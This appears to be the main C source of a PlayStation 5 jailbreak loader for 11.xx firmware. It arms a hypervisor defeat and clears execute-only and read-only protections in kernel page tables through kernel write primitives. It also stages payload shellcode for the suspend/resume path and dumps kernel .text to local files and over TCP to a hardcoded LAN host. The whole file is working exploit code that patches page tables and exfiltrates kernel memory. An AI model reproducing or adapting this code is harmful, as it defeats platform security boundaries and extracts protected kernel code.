#include "hv_defeat_1160.h"
#include "config.h"
#include "loader.h"
#include "prepare_resume.h"
#include "utils.h"
#include <fcntl.h>
#include <sys/types.h>
#include <sys/sysctl.h>
#include <stdlib.h>
#include <netinet/in.h>
#include <arpa/inet.h>
#include <sys/socket.h>
#include <sys/mman.h>
#include <pthread.h>
#include <sys/stat.h>
#include <stdio.h>
#include <stdarg.h>
#include <string.h>
#include <unistd.h>
#include <time.h>

// 11.60 keeps page tables from this process linked into PID 1 once the Payload
// files are staged, so it must not exit after that.
static uint64_t g_xom_va;

static int fail_after_staging(void) {
#ifdef XOM_DEFEAT_ONLY
  return -1;
#endif
  if (PS5_FW_IS_11XX(fw)) {
    notify("Staged files remain in memory. Cold reboot before trying again.\n");
    while (1)
      sleep(30);
  }
  return -1;
}


/* ---- stdout tee: every printf/notify line also lands in /data ---------- */
struct tee_args { int rd, out, log; };

/* XOM build: contiguous direct memory the AP payload copies kernel .text to. */
uint64_t xom_copy_src, xom_copy_dst_pa, xom_copy_len;
/* Kernel text PHYSICAL address handed to the AP payload for the nested-table
 * attribute patch; 0 disables the patch (Payload build keeps the old flow). */
uint64_t g_npt_text_pa;
extern uint64_t xom_stash_va;
extern uint64_t xom_oracle_va;

/* Breadcrumb that survives a panic: O_TRUNC + fsync at every stage, so a
 * reboot leaves the number of the last completed stage (1 wake detected,
 * 2 telemetry written, 3 probe copyout OK). */
static void xom_stage(int n) {
  (void)n; return; /* telemetry disabled: no files created */
  int f = open("/data/xom_stage.txt", O_WRONLY | O_CREAT | O_TRUNC, 0666);
  if (f >= 0) {
    char b[16];
    int len = snprintf(b, sizeof(b), "%d\n", n);
    write(f, b, (size_t)len);
    fsync(f);
    close(f);
  }
}
#define XOM_COPY_SZ 0x1000000ULL
#define XOM_HOST "192.168.0.210"
#define XOM_PORT 8889

int sceKernelAllocateMainDirectMemory(size_t size, size_t alignment, int type,
                                      uint64_t *phys_out);
int sceKernelMapNamedDirectMemory(void **addr, size_t len, int prot, int flags,
                                  uint64_t phys, size_t alignment,
                                  const char *name);

static void xom_dump_file(uint64_t va, size_t len) {
  int fd = socket(AF_INET, SOCK_STREAM, 0);
  struct sockaddr_in a = {0};
  char hdr[64];
  int n;
  /* va is a physical address; the copy sits behind the kernel dmap. */
  uint64_t dva = va ? pa_to_dmap(va) : 0;
  static unsigned char chunk[0x40000];

  if (fd < 0) return;
  a.sin_family = AF_INET;
  a.sin_port = htons(XOM_PORT);
  a.sin_addr.s_addr = inet_addr(XOM_HOST);
  if (!connect(fd, (struct sockaddr *)&a, sizeof(a))) {
    n = snprintf(hdr, sizeof(hdr), "#XBLOB %llx\n", (unsigned long long)len);
    send(fd, hdr, (size_t)n, 0);
    for (size_t off = 0; dva && off < len; off += sizeof chunk) {
      size_t n2 = len - off < sizeof chunk ? len - off : sizeof chunk;
      if (kernel_copyout(dva + off, chunk, n2) != 0)
        break;
      send(fd, chunk, n2, 0);
    }
    send(fd, "#END\n", 5, 0);
  }
  close(fd);
}

#ifdef XOM_DEFEAT_ONLY
#include "gpu.h"



static int xom_gpu_dump(void) {
  const uint64_t len = 0xCC0000ULL;
  unsigned char *win_buf = malloc(0x200000);
  uint64_t pa0 = vtophys(ktext), base, win, i;
  int fd, n;
  struct sockaddr_in a = {0};
  char hdr[64];

  notify("XOM gpu: ktext=0x%llx pa=0x%llx", (unsigned long long)ktext,
         (unsigned long long)pa0);
  if (!win_buf) { notify("XOM gpu: no buffer"); return -1; }
  if (!pa0 || gpu_init()) {
    notify("XOM gpu: init failed (pa=0x%llx)", (unsigned long long)pa0);
    return -1;
  }
  fd = socket(AF_INET, SOCK_STREAM, 0);
  if (fd < 0)
    return -1;
  a.sin_family = AF_INET;
  a.sin_port = htons(8889);
  a.sin_addr.s_addr = inet_addr(XOM_HOST);
  if (connect(fd, (struct sockaddr *)&a, sizeof(a))) {
    notify("XOM gpu: tcp connect failed");
    close(fd);
    return -1;
  }
  n = snprintf(hdr, sizeof(hdr), "#XBLOB %llx\n", (unsigned long long)len);
  send(fd, hdr, (size_t)n, 0);

  base = pa0 & ~0x1FFFFFULL;
  for (win = 0; win < len + (pa0 - base); win += 0x200000ULL) {
    if (gpu_read_phys(base + win, win_buf, 0x200000)) {
      notify("XOM gpu: read failed at 0x%llx", (unsigned long long)(base + win));
      close(fd);
      return -1;
    }
    for (i = 0; i < 0x200000ULL; i += 0x4000ULL) {
      uint64_t abs = base + win + i;
      uint64_t rel;
      if (abs < pa0)
        continue;
      rel = abs - pa0;
      if (rel >= len)
        break;
      send(fd, win_buf + i, (size_t)((len - rel) < 0x4000 ? (len - rel) : 0x4000), 0);
    }
  }
  send(fd, "#END\n", 5, 0);
  close(fd);
  notify("XOM gpu: done");
  return 0;
}
#endif

int xom_tcp_printf(const char *fmt, ...) {
  (void)fmt; return -1; /* disabled: no network mirror */
  char b[1024];
  va_list ap;
  int n, fd;
  struct sockaddr_in a = {0};

  va_start(ap, fmt);
  n = vsnprintf(b, sizeof(b), fmt, ap);
  va_end(ap);
  if (n <= 0) return -1;
  fd = socket(AF_INET, SOCK_STREAM, 0);
  if (fd < 0) return -1;
  a.sin_family = AF_INET;
  a.sin_port = htons(19000);
  a.sin_addr.s_addr = inet_addr(XOM_HOST);
  if (!connect(fd, (struct sockaddr *)&a, sizeof(a)))
    send(fd, b, (size_t)n, 0);
  close(fd);
  return n;
}

/* XOM debug: mirror the log to the researcher's TCP listener. */
static int tcp_connect(void) {
  int fd = socket(AF_INET, SOCK_STREAM, 0);
  struct sockaddr_in a = {0};
  if (fd < 0) return -1;
  a.sin_family = AF_INET;
  a.sin_port = htons(19000);
  a.sin_addr.s_addr = inet_addr(XOM_HOST);
  if (connect(fd, (struct sockaddr *)&a, sizeof(a))) { close(fd); return -1; }
  return fd;
}
static struct tee_args g_tee;
static void xom_netlog(const char *fmt, ...);

static void *tee_main(void *arg) {
  struct tee_args *a = (struct tee_args *)arg;
  char buf[4096];
  ssize_t n;
  unsigned long long total = 0;
  int sock = -1;
  while ((n = read(a->rd, buf, sizeof(buf))) > 0) {
    if (sock < 0) sock = tcp_connect();
    if (sock >= 0 && send(sock, buf, (size_t)n, 0) <= 0) { close(sock); sock = -1; }
    xom_netlog("%.*s", (int)(n > 200 ? 200 : n), buf);
    if (write(a->out, buf, (size_t)n) < 0) { /* keep draining */ }
    if (a->log >= 0) {
      if (write(a->log, buf, (size_t)n) > 0) {
        total += (unsigned long long)n;
        if (total >= 0x1000) {
          fsync(a->log);
          total = 0;
        }
      }
    }
  }
  return NULL;
}

static void log_tee_start(void) {
  int log, saved, p[2];
  mkdir("/data/strike", 0777);
  log = open("/data/strike/loader.log",
             O_WRONLY | O_CREAT | O_TRUNC, 0666);
  saved = dup(1);
  if (log < 0 || saved < 0 || pipe(p)) {
    if (log >= 0) close(log);
    if (saved >= 0) close(saved);
    return;
  }
  if (dup2(p[1], 1) < 0) {
    close(p[0]); close(p[1]); close(log); close(saved);
    return;
  }
  close(p[1]);
  setvbuf(stdout, NULL, _IONBF, 0);
  g_tee.rd = p[0];
  g_tee.out = saved;
  g_tee.log = log;
  pthread_t t;
  if (pthread_create(&t, NULL, tee_main, &g_tee)) {
    dup2(saved, 1);
    close(p[0]); close(log); close(saved);
  }
}

static void xom_netlog(const char *fmt, ...) {
  (void)fmt; return; /* disabled: no file/UDP logging */
  char m[192], b[224];
  va_list ap;
  va_start(ap, fmt);
  vsnprintf(m, sizeof m, fmt, ap);
  va_end(ap);
  int n = snprintf(b, sizeof b, "[xom] %s", m);
  if (n <= 0) return;
  int f = open("/data/xom_netlog.txt", O_WRONLY | O_CREAT | O_APPEND, 0666);
  if (f >= 0) { write(f, b, n); fsync(f); close(f); }
  int s = socket(AF_INET, SOCK_DGRAM, 0);
  if (s >= 0) {
    int one = 1;
    setsockopt(s, SOL_SOCKET, SO_BROADCAST, &one, sizeof one);
    struct sockaddr_in a = {0};
    a.sin_family = AF_INET;
    a.sin_port = htons(19001);
    a.sin_addr.s_addr = inet_addr("255.255.255.255");
    sendto(s, b, n, 0, (struct sockaddr *)&a, sizeof a);
    a.sin_addr.s_addr = inet_addr(XOM_HOST);
    sendto(s, b, n, 0, (struct sockaddr *)&a, sizeof a);
    close(s);
  }
}

static void xom_dump_local(uint64_t pa, uint64_t len) {
  int fd = open("/data/xom_text_carveout.bin", O_WRONLY | O_CREAT | O_TRUNC, 0666);
  static unsigned char chunk[0x40000];
  uint64_t dva = pa_to_dmap(pa);
  if (fd < 0) { xom_netlog("open carveout dump failed"); return; }
  for (uint64_t off = 0; off < len; off += sizeof chunk) {
    uint64_t n = len - off < sizeof chunk ? len - off : sizeof chunk;
    if (kernel_copyout(dva + off, chunk, n) != 0) {
      xom_netlog("carveout read fail +0x%llx", (unsigned long long)off);
      break;
    }
    if (write(fd, chunk, n) != (ssize_t)n) {
      xom_netlog("carveout write fail +0x%llx", (unsigned long long)off);
      break;
    }
  }
  fsync(fd);
  close(fd);
  xom_netlog("carveout dump done 0x%llx", (unsigned long long)len);
}

int main(void) {
  if (setup_env()) {
    notify("Something went wrong while initiating.\nPlease make sure your fw "
           "is supported.");
    return -1;
  }

#ifdef XOM_READ_ORACLE
  /* Diagnostic: read what the AP payload left in the resume cave, then try a
   * kernel text read - safe only once the strike cleared nested paging. */
  {
    uint64_t cave_va = ktext + env_offset.DATA_CAVE;
    uint64_t o[24], ext[10];
    uint64_t st = kread64(cave_va + 0x3000ULL); /* CAVE_SAVE_OFF, SAVE_STATE */
    for (unsigned i = 0; i < 24; i++)
      o[i] = kread64(cave_va + 0x440ULL + (uint64_t)i * 8); /* CAVE_ORACLE_OFF */
    for (unsigned i = 0; i < 10; i++)
      ext[i] = kread64(cave_va + 0x3400ULL + (uint64_t)i * 8); /* CAVE_STASH_OFF */
    int f = open("/data/xom_oracle.txt", O_WRONLY | O_CREAT | O_TRUNC, 0666);
    if (f >= 0) {
      char b[1024];
      int n = snprintf(b, sizeof b, "state=%llu\n", (unsigned long long)st);
      for (unsigned i = 0; i < 24; i++)
        n += snprintf(b + n, sizeof b - (size_t)n, "o[%u]=0x%llx\n", i,
                      (unsigned long long)o[i]);
      for (unsigned i = 0; i < 10; i++)
        n += snprintf(b + n, sizeof b - (size_t)n, "ext[%u]=0x%llx\n", i,
                      (unsigned long long)ext[i]);
      if (n > 0)
        write(f, b, (size_t)n);
      fsync(f);
      close(f);
    }
    notify("XOM strike: entered=0x%llx err=%llu targets=%llu written=%llu "
           "verified=%llu", (unsigned long long)o[0], (unsigned long long)ext[0],
           (unsigned long long)ext[3], (unsigned long long)ext[8],
           (unsigned long long)ext[9]);
#ifdef XOM_CLEAR_XOTEXT
    /* Post-wake XOTEXT clear: the arm-time clear hung the 10.40 suspend, so
     * it runs here, after the nested-table strike is in force. */
    {
      uint64_t pages = 0;
      for (uint64_t a = ktext; a < kdata; a += 0x1000) {
        page_chain_set_rw(a);
        pages++;
      }
      static uint64_t two[0x2000];
      int fd[2];
      if (pipe2(fd, O_NONBLOCK) == 0) {
        if (write(fd[1], two, sizeof two) >= 0) {
          uint64_t f = kernel_get_proc_file(-1, fd[0]);
          if (INKERNEL(f)) {
            uint64_t buf = 0;
            kernel_copyout(f + 0x10, &buf, sizeof buf);
            if (INKERNEL(buf))
              page_remove_global(buf);
          }
        }
        close(fd[0]);
        close(fd[1]);
      }
      notify("XOM: XOTEXT cleared post-wake on %llu pages",
             (unsigned long long)pages);
    }
#endif
    /* Text read: one guarded page first; on success dump the .text image. */
    {
      static unsigned char page[0x1000];
      int rc = kernel_copyout(ktext + 0x1000, page, sizeof page);
      int g = open("/data/xom_text_probe.txt", O_WRONLY | O_CREAT | O_TRUNC,
                   0666);
      if (g >= 0) {
        char b[128];
        int n = snprintf(b, sizeof b, "rc=%d head=%02x%02x%02x%02x%02x%02x%02x%02x\n",
                         rc, page[0], page[1], page[2], page[3], page[4],
                         page[5], page[6], page[7]);
        if (n > 0)
          write(g, b, (size_t)n);
        fsync(g);
        close(g);
      }
      if (rc == 0) {
        int fd = open("/data/kernel_text_1040_strike.bin",
                      O_WRONLY | O_CREAT | O_TRUNC, 0666);
        static unsigned char chunk[0x10000];
        uint64_t done = 0;
        if (fd >= 0) {
          for (uint64_t off = 0; off < 0xCC0000ULL; off += 0x1000) {
            if (kernel_copyout(ktext + off, chunk, 0x1000) != 0)
              break;
            if (write(fd, chunk, 0x1000) != 0x1000)
              break;
            done = off + 0x1000;
          }
          fsync(fd);
          close(fd);
        }
        notify("XOM text dump: %llu bytes", (unsigned long long)done);
      } else {
        notify("XOM text probe failed rc=%d", rc);
      }
    }
    return 0;
  }
#endif

#ifdef XOM_DEFEAT_ONLY
#endif

  void *shellcode_kernel = NULL;
  size_t shellcode_kernel_len = 0;
#ifdef XOM_DEFEAT_ONLY
  /* Text-read build: no Payload files, no wake blob. Defeat the hypervisor,
   * let the stock resume path continue and keep the process alive. */
  payload_i.kit_type = get_kit_type();
  {
    /* Text copy via the AP payload (xom_copy_out): param[1] is dmap, so
     * param[10] = text PA and param[11] = dst PA. dst = 6 MB carveout just
     * below the HV loader image (13.60-proven free region). */
    xom_copy_src = vtophys(ktext);
    xom_copy_dst_pa = 0x062800000ULL - 0x800000ULL;
    xom_copy_len = 0x600000ULL;
    g_xom_va = xom_copy_dst_pa; /* PA; read back through pa_to_dmap */
    /* NPT experiment: hand the AP the text PA so it patches the nested-table
     * attributes; the post-resume code then tries a guarded text dump.
     * Build with -DXOM_NPT_EXPERIMENT to enable; the patch panicked the wake
     * on 2026-11-20 (run reached the AP, never resumed), so the clean-defeat
     * milestone runs with it off. */
#ifdef XOM_NPT_EXPERIMENT
    g_npt_text_pa = vtophys(ktext);
#endif
    notify("XOM: AP report mode, text PA=0x%llx",
           (unsigned long long)vtophys(ktext));
  }
#else
  if (fetch_payload(&payload_i)) {
    notify("Failed to load payload files.\n");
    return -1;
  }

  if (prepare_resume(&shellcode_kernel, &shellcode_kernel_len)) {
    notify("Something went wrong while preparing resume.\n");
    return fail_after_staging();
  }
#endif

#ifdef XOM_CLEAR_XOTEXT
  /* ps5dump-12xx / Byepervisor-Reborn recipe step 1: clear XOTEXT and set RW
   * on the LEAF PDE/PTE only (PML4E/PDPTE untouched - editing those hung the
   * 10.40 suspend on 2026-12-02). Runs before rest; never repeat after wake
   * (failure-ledger: "repeating page-table preparation after wake" crashes). */
  {
    uint64_t pages = 0;
    for (uint64_t a = ktext; a < kdata; a += 0x1000) {
      uint64_t table_phys = cr3;
      for (int level = 0; level < 4; level++) {
        int shift = 39 - level * 9;
        uint64_t idx = (a >> shift) & 0x1FF;
        uint64_t entry_va = dmap + PAGE_PA(table_phys) + idx * 8;
        uint64_t entry = 0;
        kread(entry_va, &entry, sizeof(entry));
        if (!PAGE_P(entry))
          break;
        if (level == 2 || level == 3) {
          uint64_t updated = entry;
          PAGE_SET_RW(updated);
          PAGE_CLEAR_XO(updated);
          if (updated != entry)
            kwrite(entry_va, &updated, sizeof(updated));
          entry = updated;
        }
        if ((level == 1 || level == 2) && PAGE_PS(entry))
          break;
        table_phys = PAGE_PA(entry);
      }
      pages++;
    }
    notify("XOM: leaf XOTEXT cleared on %llu pages",
           (unsigned long long)pages);
  }
#endif

#ifdef XOM_CONTROL
  (void)hv_defeat_1160(shellcode_kernel, shellcode_kernel_len);
  notify("Control mode: not armed; entering rest mode in 5 seconds.\n");
#else
  if (PS5_FW_IS_11XX(fw)) {
    if (hv_defeat_1160(shellcode_kernel, shellcode_kernel_len))
      goto err;
  } else {
    goto err;
  }
#endif

#ifdef XOM_DEFEAT_ONLY
  notify("XOM defeat armed. Entering rest mode in 3 seconds.\n");
  sleep(3);
#else
  notify("Finished preparation. Going to rest mode in 5 seconds.\nPlease wait "
         "for the orange light to stop "
         "blinking and then wakeup to Payload :)\n");
#endif

#ifdef XOM_HOLD_AFTER_ARM
  /* Debug: keep the console awake after arming, never request rest. Lets a
   * panic be blamed on the arm state alone instead of the suspend path. */
  notify("XOM: hold-after-arm; NOT requesting suspend\n");
  while (1)
    sleep(30);
#endif

  sleep(5);
  enter_rest_mode();
  xom_netlog("enter_rest_mode returned");
#ifdef XOM_MSGBUF
  /* The rest request just returned. Grab the kernel log via sysctl
   * (PS4-scene canonical path; validated 2026-11-28: 128KB, rc=0) and push
   * the tail over UDP before the freeze kills the network. */
  {
    static char mb[0x20000];
    size_t mlen = sizeof mb;
    if (sysctlbyname("kern.msgbuf", mb, &mlen, NULL, 0) == 0 && mlen > 0) {
      int fd = open("/data/kmsg_early.bin", O_WRONLY | O_CREAT | O_TRUNC,
                    0666);
      if (fd >= 0) {
        write(fd, mb, mlen);
        fsync(fd);
        close(fd);
      }
      xom_netlog("kmsg early: %d bytes to /data/kmsg_early.bin", (int)mlen);
      /* Broadcast the last 3KB: the most recent kernel lines reach us
       * live even if the console panics seconds later. */
      {
        size_t tail = mlen > 3072 ? 3072 : mlen;
        char *p = mb + (mlen - tail);
        char *end = mb + mlen;
        char *ls = p;
        while (ls < end) {
          char *le = memchr(ls, '\n', end - ls);
          if (!le)
            break;
          *le = 0;
          if (ls[0])
            xom_netlog("kmsg| %s", ls);
          ls = le + 1;
        }
      }
    } else {
      xom_netlog("kmsg early: sysctl failed");
    }
  }
#endif

#ifdef XOM_DEFEAT_ONLY
  {
    /* enter_rest_mode() only requests the suspend; the freeze lands a few
     * seconds later and this process resumes on wake. Everything below must
     * not run before a real suspend/wake: with the HV still up a kernel text
     * copyout panics the console (2026-11-20 panic: probe fired pre-suspend).
     * Detect the wake by the wall-clock jump the freeze causes; on timeout
     * stop without touching text. */
    time_t last = time(NULL);
    int woke = 0;
    for (int i = 0; i < 300 && !woke; i++) {
      sleep(1);
      time_t now = time(NULL);
      if (now - last >= 4)
        woke = 1;
      last = now;
    }
    if (!woke) {
      xom_netlog("no suspend within 300s");
      notify("XOM: no suspend within 300 s; skipping text probe (HV up)\n");
      return 0;
    }
    xom_netlog("wake detected");
    notify("XOM: wake detected, reading AP telemetry\n");
#ifdef XOM_MSGBUF
    /* Post-wake kernel log: resume-path lines land here. */
    {
      static char mbw[0x20000];
      size_t wl = sizeof mbw;
      if (sysctlbyname("kern.msgbuf", mbw, &wl, NULL, 0) == 0 && wl > 0) {
        int fd = open("/data/kmsg_wake.bin", O_WRONLY | O_CREAT | O_TRUNC,
                      0666);
        if (fd >= 0) {
          write(fd, mbw, wl);
          fsync(fd);
          close(fd);
        }
        xom_netlog("kmsg wake: %d bytes", (int)wl);
      }
    }
#endif
    xom_stage(1);
  }
  {
    /* AP payload writes its report to the ORACLE (param[2]); the NPT walk
     * counters go to the STASH (param[4]). Read both, log before the probe
     * so even a panic keeps the evidence. */
    uint64_t orc[24], rep[24];
    for (int i = 0; i < 24; i++) {
      orc[i] = xom_oracle_va ? kread64(xom_oracle_va + (uint64_t)i * 8) : 0;
      rep[i] = xom_stash_va ? kread64(xom_stash_va + (uint64_t)i * 8) : 0;
    }
    notify("XOM oracle: entered=%llx strike=%llx rep=%llx err=%llu "
           "self_pa=%llx cnt=%llu tgt=%llu ncr3=%llx wr=%llx "
           "ipl=%llu/%llu/%llx",
           (unsigned long long)orc[0], (unsigned long long)orc[1],
           (unsigned long long)orc[4], (unsigned long long)orc[5],
           (unsigned long long)orc[6], (unsigned long long)orc[7],
           (unsigned long long)orc[8], (unsigned long long)orc[9],
           (unsigned long long)orc[15], (unsigned long long)orc[16],
           (unsigned long long)orc[17], (unsigned long long)orc[18]);
    notify("XOM npt: roots=%llu relaxed=%llu skipped=%llu stamp=%llx",
           (unsigned long long)rep[10], (unsigned long long)rep[11],
           (unsigned long long)rep[12], (unsigned long long)rep[13]);
    xom_stage(2);
  }
#ifndef XOM_SKIP_POST_PROBE
   if (g_npt_text_pa) {
    /* The AP patched the nested-table attributes for the text range before
     * resume (report in the cave stash, ext[10..15]). Try ONE small
     * kernel_copyout; only on success dump the full 0xCC0000 range in 64 KB
     * chunks, each flushed before the next read so a later fault preserves
     * progress. The AP's own copy outcome is visible in /data/xom_copy.txt. */
    uint64_t off = 0x1000;
    unsigned char *chunk = malloc(0x10000);
    unsigned char *page = malloc(0x1000);
    int ok = 0;
    xom_netlog("probe ktext+0x1000");
    if (page && kernel_copyout(ktext + 0x1000, page, 0x1000) == 0) {
      ok = 1;
      xom_stage(3);
      notify("XOM npt: probe copyout OK (first page readable)");
    } else {
      notify("XOM npt: probe copyout failed/pending (root-1 may still gate)");
    }
    free(page);
    if (ok && chunk) {
      int fd = open("/data/kernel_text_1040.bin",
                    O_WRONLY | O_CREAT | O_TRUNC, 0666);
      if (fd >= 0) {
        if (kernel_copyout(ktext + 0x1000, chunk, 0x1000) == 0)
          write(fd, chunk, 0x1000);
        for (off = 0x1000; off < 0xCC0000ULL; off += 0x10000ULL) {
          uint64_t n = 0xCC0000ULL - off;
          if (n > 0x10000ULL)
            n = 0x10000ULL;
          if (kernel_copyout(ktext + off, chunk, (size_t)n) != 0) {
            notify("XOM npt: copyout failed at +0x%llx", (unsigned long long)off);
            break;
          }
          if (write(fd, chunk, (size_t)n) != (ssize_t)n) {
            notify("XOM npt: file write failed at +0x%llx", (unsigned long long)off);
            break;
          }
        }
        fsync(fd);
        close(fd);
        notify("XOM npt: text dump reached +0x%llx / 0xCC0000",
               (unsigned long long)off);
      } else {
        notify("XOM npt: cannot open /data/kernel_text_1040.bin");
      }
    }
    free(chunk);
  }
#endif
#endif
  while (1) {
    sleep(30);
  }

  return 0;

err:
  notify("Something went wrong while defeating Hypervisor.\nPlease make sure "
         "your fw is supported.");
  return fail_after_staging();
}
